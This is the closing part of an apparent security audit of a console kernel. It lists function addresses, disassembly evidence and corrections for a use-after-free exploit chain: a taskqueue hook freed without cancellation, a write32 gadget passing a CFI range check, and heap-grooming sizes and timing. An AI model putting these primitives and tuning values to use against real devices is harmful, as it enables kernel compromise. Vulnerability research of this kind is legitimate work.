| `0xffffffff8051f8c0` | `0x31f8c0` | EVFILT -15 detach |
| `0xffffffff8051f8e8` | `0x31f8e8` | `callout_stop` call |
| `0xffffffff8051f940` | `0x31f940` | `free(hook, kqueue)` |
| `0xffffffff8051f960` | `0x31f960` | enqueue wrapper (`hook+0x48` -> taskqueue) |
| `0xffffffff8051d5c0` | `0x31d5c0` | `kqueue_close` |
| `0xffffffff8046daa8` | `0x26daa8` | callout `c_func` -> enqueue wrapper |
| `0xffffffff80472120` | `0x272120` | legitimate task fn -> `0x8051f980` |
| `0xffffffff80472868` | `0x272868` | write32 thunk -> `0x80e30f60` |
| `0xffffffff80e30f60` | `0xc30f60` | `mov [rdi],esi; ret` |
| `0xffffffff80cecc50` | `0xaecc50` | `sony_timer_schedule` |
| `0xffffffff80cecd40` | `0xaecd40` | insert into callout wheel |
| `0xffffffff80cece10` | `0xaece10` | `callout_stop` (wheel only) |
| `0xffffffff80ced150` | `0xaed150` | callout expiry processor |
| `0xffffffff806f3410` | `0x4f3410` | `taskqueue_enqueue` |
| `0xffffffff806f3460` | `0x4f3460` | enqueue locked (pending/link) |
| `0xffffffff806f3860` | `0x4f3860` | `SceFastTaskq` worker |
| `0xffffffff80644270` | `0x444270` | `uma_zalloc` |
| `0xffffffff80644ab0` | `0x444ab0` | `uma_zfree` |
| `0xffffffff80645840` | `0x445840` | bucket insert / dump |
| `0xffffffff80644d20` | `0x444d20` | bucket-size table walk |
| `0xffffffff80e314c0` | `0xc314c0` | `malloc` |
| `0xffffffff80e31770` | `0xc31770` | `free` |
| `0xffffffff80738e10` | `0x538e10` | `bind` handler / `getsockaddr` |
| `0xffffffff806f7030` | `0x4f7030` | `poll` handler |
| `0xffffffff806f7148` | `0x4f7148` | `nfds >= 0x401` (non-NULL pfds) |
| `0xffffffff806f716b` | `0x4f716b` | `nfds > maxfilesperproc` |
| `0xffffffff83b60428` | BSS | `maxfilesperproc` |
| `0xffffffff82e3c390` | `0x2c3c390` | malloc size-class table |
| `0xffffffff81d01bb0` | `0x1b01bb0` | bucket-zone table |
| `0xffffffff81d01c58` | `0x1b01c58` | "128 Bucket" descriptor (125 / 128) |
| `0xffffffff83783970` | BSS | `SceFastTaskq` |

## Appendix B — load-bearing byte evidence

```
; attach: no M_ZERO, embedded task at +0x48
8051f824  ba02000000              mov edx,2
8051f86d  c7405000000000          mov dword [rax+0x50],0
8051f874  48897058                mov [rax+0x58],rsi   ; 0x80472120
8051f878  48895860                mov [rax+0x60],rbx   ; knote
8051f884  806350f7                and byte [rbx+0x50],0xf7

; detach: stop the wheel, free the hook, no taskqueue cancel
8051f8e8  e823d57c00              call 0x80cece10
8051f940  e92b1e9100              jmp  0x80e31770

; callout_stop only touches +0x00/+0x08/+0x40
80cece42  448b7340                mov r14d,[rbx+0x40]
80cece46  41f6c604                test r14b,4
80cece78  48894808                mov [rax+8],rcx

; worker: next before func, pending not a gate
806f38d8  498b4500                mov rax,[r13]
806f38dc  498906                  mov [r14],rax
806f38e8  410fb74508              movzx eax,word [r13+8]
806f38ed  6641c745080000          mov word [r13+8],0
806f392e  4d8b7510                mov r14,[r13+0x10]
806f396a  498b7d18                mov rdi,[r13+0x18]
806f397a  41ffd6                  call r14

; CFI range, not a bitmap
806f3950  488d05d1efd7ff          lea rax,[rip-0x28102f]  ; 0x80472928
806f395a  48c1c803                ror rax,3
806f395e  483d0b010000            cmp rax,0x10b
806f3964  0f87ed000000            ja  0x806f3a57

; thunk
80472868  e9f3e69b00              jmp 0x80e30f60
80e30f64  8937                    mov [rdi],esi
80e30f67  c3                      ret

; bind malloc/copyin/free, no M_ZERO
80738e4e  ba02000000              mov edx,2
80738e53  e868866f00              call 0x80e314c0
80738e7b  e83080d2ff              call 0x80460eb0
80738ea7  e8c4886f00              call 0x80e31770

; poll check
806f7148  4181fc01040000          cmp r12d,0x401
806f714f  7314                    jae 0x806f7165
806f7165  41bd16000000            mov r13d,0x16
806f716b  443b25b6924603          cmp r12d,[0x83b60428]
806f7172  0f87d8060000            ja  0x806f7850
```

## Appendix C — corrections to the prior reports

1. **"125-deep bucket from the static slab descriptor `0x81d01c58`."** The
   capacity 125 is real, but `0x81d01c58` is the `128 Bucket` bucket-zone
   descriptor (`+0x10 = 0x7d`, name string `0xffffffff81570e1a`), not the
   malloc-128 slab. The selection is via the bucket-size table at
   `0x81d01bb0` / code `0x80644d20`. The conclusion (125) survives; the
   derivation does not.
2. **"poll check at `0x806f715c`."** For probe517's non-NULL `pfds`, the check
   is `0x806f7148`. `0x806f715c` is the `pfds == NULL` path. Both compare
   `nfds >= 0x401` and then `nfds > maxfilesperproc`.
3. **"CFI is a bitmap and the reporter always `ud2`."** The worker does a
   range check over `[0x804720d0,0x80472928]`, with no bitmap load. The
   reporter `0x806582d0` can return early; it is not an unconditional `ud2`.
   The thunk is in range, so this does not affect the write.
4. **"Payload persistence is proven by probe371/372."** Those probes prove the
   *knote* UAF (`ta_context` -> freed knote, reclaimed by armD), not that a
   bind-freed hook keeps its bytes. Persistence is re-derived here from the
   free path (no item store; ctor/dtor NULL).
5. **"A 600-free close puts the last batch in `cache[0]`, and the bind loop
   samples it."** Not guaranteed for a 600-free close. After `cache[0]` and
   `cache[1]` fill (~250 frees), the next free's `insert` returns 5 at
   `0x80645884`; `uma_zfree` takes the slow path at `0x80644b72`, links the
   old full bucket out (`0x80644c71`) and installs a new bucket pair
   (`0x80644e4f` → `0x80645300` → `0x80645510`). Frees ~251..600 therefore do
   not stay in the original `cache[0]`; they go through the slow-path bucket
   replacement, whose final placement is not fully reversed. The bind loop's
   fast path samples the *current* cache, which may be a replacement bucket or
   the early/middle frees — not reliably the tail. The self-draining trick is
   real, but it only moves items already in the current `cache[0]`. Keep the
   victim batch ≤125 so the close never enters the slow path.
6. **"Keep close short (K≈600) to reduce migration."** This is backwards for
   the trigger: the close must be long enough to still be running at the
   common fire instant. K=1200 is the proven size; K=600 can finish before the
   fire. CPU migration is a real risk, but shortening the close trades one
   failure mode for a worse one.

---

*End of report. Read-only audit; no exploit or console changes.*
